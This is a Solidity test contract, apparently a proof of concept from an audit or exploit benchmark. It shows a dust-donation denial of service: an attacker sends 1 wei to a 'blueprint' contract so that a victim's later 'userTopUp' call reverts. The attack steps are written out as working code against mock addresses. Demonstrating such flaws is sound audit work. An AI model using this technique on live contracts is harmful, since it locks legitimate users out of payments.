// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9117_L10b1b3_r4 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        // Admin setup: enable payment token and set cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim has tokens and approves blueprint (normal setup)
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Probe before: victim userTopUp succeeds
        bytes memory dataBefore = abi.encodeWithSignature("userTopUp(address,uint256)", address(mockToken), 10e18);
        vm.prank(VICTIM);
        bool okBefore = _probe("userTopUp", address(blueprint), dataBefore);
        assertTrue(okBefore, "before probe should succeed");

        // Attacker donates 1 wei to blueprint (dust donation)
        mockToken.mint(ATTACKER, 1);
        vm.prank(ATTACKER);
        mockToken.transfer(address(blueprint), 1);

        // Probe after: fresh userTopUp should revert (DoS) if balance-based accounting exists
        bytes memory dataAfter = abi.encodeWithSignature("userTopUp(address,uint256)", address(mockToken), 20e18);
        vm.prank(VICTIM);
        bool okAfter = _probe("userTopUp", address(blueprint), dataAfter);
        assertFalse(okAfter, "after probe should revert (DoS)");
    }
}
